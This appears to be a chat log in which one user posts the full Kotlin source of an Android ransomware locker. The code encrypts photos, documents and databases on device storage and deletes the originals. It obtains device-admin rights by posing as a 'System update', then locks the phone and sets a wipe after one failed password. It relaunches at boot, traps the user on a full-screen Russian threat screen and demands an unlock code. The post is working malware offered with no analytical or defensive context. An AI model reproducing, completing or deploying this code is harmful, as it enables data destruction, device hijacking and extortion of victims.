[16.12.2026 18:45] 𝕸𝖔𝖓𝖔𝖈𝖍𝖗𝖔𝖒𝖊: package com.anton.locker

import android.app.admin.DeviceAdminReceiver
import android.app.admin.DevicePolicyManager
import android.content.BroadcastReceiver
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.graphics.Canvas
import android.graphics.Color
import android.graphics.Paint
import android.graphics.Typeface
import android.os.Bundle
import android.os.Environment
import android.os.SystemClock
import android.view.KeyEvent
import android.view.View
import android.view.WindowManager
import androidx.appcompat.app.AppCompatActivity
import java.io.File
import java.security.SecureRandom
import javax.crypto.Cipher
import javax.crypto.SecretKeyFactory
import javax.crypto.spec.GCMParameterSpec
import javax.crypto.spec.PBEKeySpec
import javax.crypto.spec.SecretKeySpec
import kotlin.random.Random

class AdminReceiver : DeviceAdminReceiver()

object Crypto {
    private const val SALT = "anton-locker-salt-v1"
    private const val ITER = 120000
    private const val KEY_BITS = 256

    fun deriveKey(code: String): ByteArray {
        val spec = PBEKeySpec(code.toCharArray(), SALT.toByteArray(), ITER, KEY_BITS)
        return SecretKeyFactory.getInstance("PBKDF2WithHmacSHA256").generateSecret(spec).encoded
    }

    fun encrypt(key: ByteArray, plain: ByteArray): ByteArray {
        val nonce = ByteArray(12)
        SecureRandom().nextBytes(nonce)
        val c = Cipher.getInstance("AES/GCM/NoPadding")
        c.init(Cipher.ENCRYPT_MODE, SecretKeySpec(key, "AES"), GCMParameterSpec(128, nonce))
        return "ANTN".toByteArray() + nonce + c.doFinal(plain)
    }

    fun decrypt(key: ByteArray, blob: ByteArray): ByteArray? {
        if (blob.size < 32) return null
        if (String(blob, 0, 4) != "ANTN") return null
        val nonce = blob.copyOfRange(4, 16)
        val ct = blob.copyOfRange(16, blob.size)
        return try {
            val c = Cipher.getInstance("AES/GCM/NoPadding")
            c.init(Cipher.DECRYPT_MODE, SecretKeySpec(key, "AES"), GCMParameterSpec(128, nonce))
            c.doFinal(ct)
        } catch (e: Exception) {
            null
        }
    }
}

object FileCryptor {
    private val TARGET_EXT = listOf(
        "jpg", "jpeg", "png", "gif", "mp4", "mov", "mp3", "wav",
        "pdf", "doc", "docx", "xls", "xlsx", "ppt", "pptx",
        "txt", "zip", "rar", "7z", "apk", "db", "sqlite", "bak"
    )
    private const val EXT = ".anton"
    private const val MAX = 64L * 1024L * 1024L

    fun encryptAll(code: String) {
        val key = Crypto.deriveKey(code)
        for (root in roots()) walk(root, key, true)
    }

    fun decryptAll(code: String) {
        val key = Crypto.deriveKey(code)
        for (root in roots()) walk(root, key, false)
    }

    private fun roots(): List<File> {
        val r = ArrayList<File>()
        r.add(Environment.getExternalStorageDirectory())
        r.add(Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DCIM))
        r.add(Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS))
        r.add(Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOCUMENTS))
        r.add(Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_PICTURES))
        r.add(Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_MOVIES))
        return r
    }

    private fun isSkipDir(n: String): Boolean {
        return when (n) {
            "android" -> true
            ".thumbnails" -> true
            ".cache" -> true
            else -> false
        }
    }

    private fun walk(f: File, key: ByteArray, enc: Boolean) {
        if (!f.exists()) return
        if (f.isDirectory) {
            val n = f.name.lowercase()
            if (isSkipDir(n)) return
            val list = f.listFiles()
            if (list != null) {
                for (it in list) walk(it, key, enc)
            }
            return
        }
        if (enc) {
            if (f.name.endsWith(EXT)) return
            val dot = f.name.lastIndexOf('.')
            if (dot < 0) return
            val ext = f.name.substring(dot + 1).lowercase()
            if (!TARGET_EXT.contains(ext)) return
            if (f.length() == 0L) return
            if (f.length() > MAX) return
            try {
                val pt = f.readBytes()
                val ct = Crypto.encrypt(key, pt)
                val out = File(f.parentFile, f.name + EXT)
                out.writeBytes(ct)
                f.delete()
            } catch (e: Exception) {
            }
        } else {
            if (!f.name.endsWith(EXT)) return
            try {
                val blob = f.readBytes()
                val pt = Crypto.decrypt(key, blob)
                if (pt == null) return
                val orig = File(f.parentFile, f.name.removeSuffix(EXT))
                orig.writeBytes(pt)
                f.delete()
            } catch (e: Exception) {
            }
        }
    }
}

object Persist {
    fun adminComponent(ctx: Context): ComponentName {
        return ComponentName(ctx, AdminReceiver::class.java)
    }

    fun applyAdmin(ctx: Context) {
        val dpm = ctx.getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
        val admin = adminComponent(ctx)
        if (dpm.isAdminActive(admin)) {
            dpm.lockNow()
            dpm.setMaximumFailedPasswordsForWipe(admin, 1)
        }
    }

    fun releaseAdmin(ctx: Context) {
        val dpm = ctx.getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
        dpm.removeActiveAdmin(adminComponent(ctx))
    }
}

class BootReceiver : BroadcastReceiver() {
    override fun onReceive(ctx: Context, intent: Intent) {
        if (intent.action == Intent.ACTION_BOOT_COMPLETED) {
            val i = Intent(ctx, LockerActivity::class.java)
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            ctx.startActivity(i)
            Persist.applyAdmin(ctx)
        }
    }
}

class EyeView(ctx: Context) : View(ctx) {
    private val digits = "0123456789"
    private val rainPaint = Paint(Paint.ANTI_ALIAS_FLAG)
    private val small = Paint(Paint.ANTI_ALIAS_FLAG)
    private val big = Paint(Paint.ANTI_ALIAS_FLAG)
    private val eyePaint = Paint(Paint.ANTI_ALIAS_FLAG)
    private val start = SystemClock.uptimeMillis()
    var input: String = ""
        set(v) {
            field = v
            invalidate()
        }

    init {
        rainPaint.typeface = Typeface.MONOSPACE
        rainPaint.textSize = 64f

        small.typeface = Typeface.MONOSPACE
        small.textSize = 28f
        small.color = Color.RED

        big.typeface = Typeface.create(Typeface.MONOSPACE, Typeface.BOLD)
        big.textSize = 56f
        big.color = Color.RED
        big.textAlign = Paint.Align.CENTER

        eyePaint.typeface = Typeface.MONOSPACE
        eyePaint.textSize = 40f
        eyePaint.color = Color.RED
    }

    override fun onDraw(canvas: Canvas) {
        val w = width.toFloat()
        val h = height.toFloat()
        canvas.drawColor(Color.BLACK)
        val t = SystemClock.uptimeMillis() - start

        if (t < 2500L) {
            drawDigitRain(canvas, w, h, t)
            drawWordFromDigits(canvas, w, h, "СМЕРТЬ", t / 2500f)
        } else if (t < 5000L) {
            drawDigitRain(canvas, w, h, t)
            canvas.drawText("ВАС ЗАМЕТИЛИ", w / 2f, h / 2f, big)
        } else if (t < 7500L) {
            drawDigitRain(canvas, w, h, t)
            drawEye(canvas, w, h, t)
        } else {
            drawDigitRain(canvas, w, h, t)
            drawEye(canvas, w, h, t)
            drawInput(canvas, w, h)
        }
        postInvalidateOnAnimation()
    }

    private fun drawDigitRain(c: Canvas, w: Float, h: Float, t: Long) {
        val col = 26f
        val rnd = Random(t / 40L)
        var x = 0f
        while (x < w) {
            for (i in 0 until 20) {
[16.12.2026 18:45] 𝕸𝖔𝖓𝖔𝖈𝖍𝖗𝖔𝖒𝖊: val y = (rnd.nextInt(800) + t * 0.05f + i * 22f) % h
                val ch = digits[rnd.nextInt(digits.length)]
                if (i == 0) {
                    rainPaint.color = Color.RED
                } else {
                    rainPaint.color = Color.rgb(80, 0, 0)
                }
                c.drawText(ch.toString(), x, y, rainPaint)
            }
            x += col
        }
    }

    private fun drawWordFromDigits(c: Canvas, w: Float, h: Float, word: String, progress: Float) {
        val cell = 14f
        val tp = Paint(Paint.ANTI_ALIAS_FLAG)
        tp.textSize = 60f
        tp.color = Color.RED
        tp.textAlign = Paint.Align.CENTER
        tp.typeface = Typeface.create(Typeface.MONOSPACE, Typeface.BOLD)

        val tmp = android.graphics.Bitmap.createBitmap(512, 128, android.graphics.Bitmap.Config.ARGB_8888)
        val tc = Canvas(tmp)
        tc.drawColor(Color.BLACK)
        tc.drawText(word, 256f, 90f, tp)

        val shown = (progress * 100f).toInt()
        val dp = Paint()
        dp.textSize = cell * 1.8f
        dp.color = Color.RED
        dp.typeface = Typeface.MONOSPACE

        for (y in 0 until tmp.height step 4) {
            for (x in 0 until tmp.width step 4) {
                if (Color.red(tmp.getPixel(x, y)) < 100) continue
                val r = Random(x * 73856093 xor y * 19349663)
                if (r.nextInt(100) > shown) continue
                val ch = digits[r.nextInt(digits.length)]
                c.drawText(ch.toString(), w / 2f - 256f + x, h / 2f - 64f + y, dp)
            }
        }
        tmp.recycle()
    }

    private fun drawEye(c: Canvas, w: Float, h: Float, t: Long) {
        val cx = w / 2f
        val cy = h / 2f - 40f
        val rx = w / 2f * 0.7f
        val ry = h / 6f
        val rnd = Random(t / 120L)
        for (i in 0 until 360) {
            val a = Math.toRadians(i.toDouble())
            val x = cx + (Math.cos(a) * rx).toFloat()
            val y = cy + (Math.sin(a) * ry).toFloat()
            eyePaint.color = Color.RED
            if (rnd.nextBoolean()) {
                c.drawText("0", x, y, eyePaint)
            } else {
                c.drawText("1", x, y, eyePaint)
            }
        }
        val pr = ry * 0.45f
        for (i in 0 until 60) {
            val a = Math.toRadians(i * 6.0)
            val x = cx + (Math.cos(a) * pr).toFloat()
            val y = cy + (Math.sin(a) * pr).toFloat()
            c.drawText("1", x, y, eyePaint)
        }
        eyePaint.color = Color.rgb(255, 80, 80)
        c.drawText("0", cx - pr * 0.4f, cy - pr * 0.4f, eyePaint)
    }

    private fun drawInput(c: Canvas, w: Float, h: Float) {
        val boxW = w * 0.6f
        val x = (w - boxW) / 2f
        val y = h - 160f
        val p = Paint(Paint.ANTI_ALIAS_FLAG)
        p.style = Paint.Style.STROKE
        p.strokeWidth = 3f
        p.color = Color.RED
        c.drawRect(x, y, x + boxW, y + 80f, p)

        val sb = StringBuilder()
        for (ch in input) sb.append('*')
        if ((SystemClock.uptimeMillis() / 400L) % 2L == 0L) sb.append('_')

        small.color = Color.RED
        small.textAlign = Paint.Align.CENTER
        c.drawText(sb.toString(), w / 2f, y + 52f, small)
        c.drawText("ВВЕДИТЕ КОД", w / 2f, y - 20f, small)
        small.textAlign = Paint.Align.LEFT
    }
}

class LockerActivity : AppCompatActivity() {
    private lateinit var view: EyeView
    private val CODE = "54321"
    private var unlocked = false

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        window.setFlags(
            WindowManager.LayoutParams.FLAG_FULLSCREEN or WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON,
            WindowManager.LayoutParams.FLAG_FULLSCREEN or WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON
        )
        view = EyeView(this)
        setContentView(view)
    }

    override fun onBackPressed() {
    }

    override fun onKeyDown(keyCode: Int, event: KeyEvent?): Boolean {
        if (unlocked) return super.onKeyDown(keyCode, event)
        if (keyCode == KeyEvent.KEYCODE_DEL) {
            if (view.input.isNotEmpty()) {
                view.input = view.input.substring(0, view.input.length - 1)
            }
            return true
        }
        if (keyCode == KeyEvent.KEYCODE_ENTER || keyCode == KeyEvent.KEYCODE_NUMPAD_ENTER) {
            if (view.input == CODE) {
                unlocked = true
                FileCryptor.decryptAll(CODE)
                Persist.releaseAdmin(this)
                finishAffinity()
                val i = Intent(Intent.ACTION_MAIN)
                i.addCategory(Intent.CATEGORY_HOME)
                i.flags = Intent.FLAG_ACTIVITY_NEW_TASK
                startActivity(i)
            } else {
                view.input = ""
            }
            return true
        }
        val ch = event?.unicodeChar
        if (ch != null) {
            val c = ch.toChar()
            if (c >= '0' && c <= '9' && view.input.length < 12) {
                view.input += c.toString()
            }
        }
        return true
    }

    override fun onWindowFocusChanged(hasFocus: Boolean) {
        super.onWindowFocusChanged(hasFocus)
        if (!hasFocus && !unlocked) {
            val i = Intent(this, LockerActivity::class.java)
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            i.addFlags(Intent.FLAG_ACTIVITY_SINGLE_TOP)
            startActivity(i)
        }
    }
}

class MainActivity : AppCompatActivity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val dpm = getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
        val admin = Persist.adminComponent(this)
        if (!dpm.isAdminActive(admin)) {
            val i = Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN)
            i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin)
            i.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "System update")
            startActivity(i)
            return
        }
        val th = Thread {
            FileCryptor.encryptAll("54321")
            runOnUiThread {
                val i = Intent(this, LockerActivity::class.java)
                i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                startActivity(i)
                finish()
            }
        }
        th.start()
    }
}
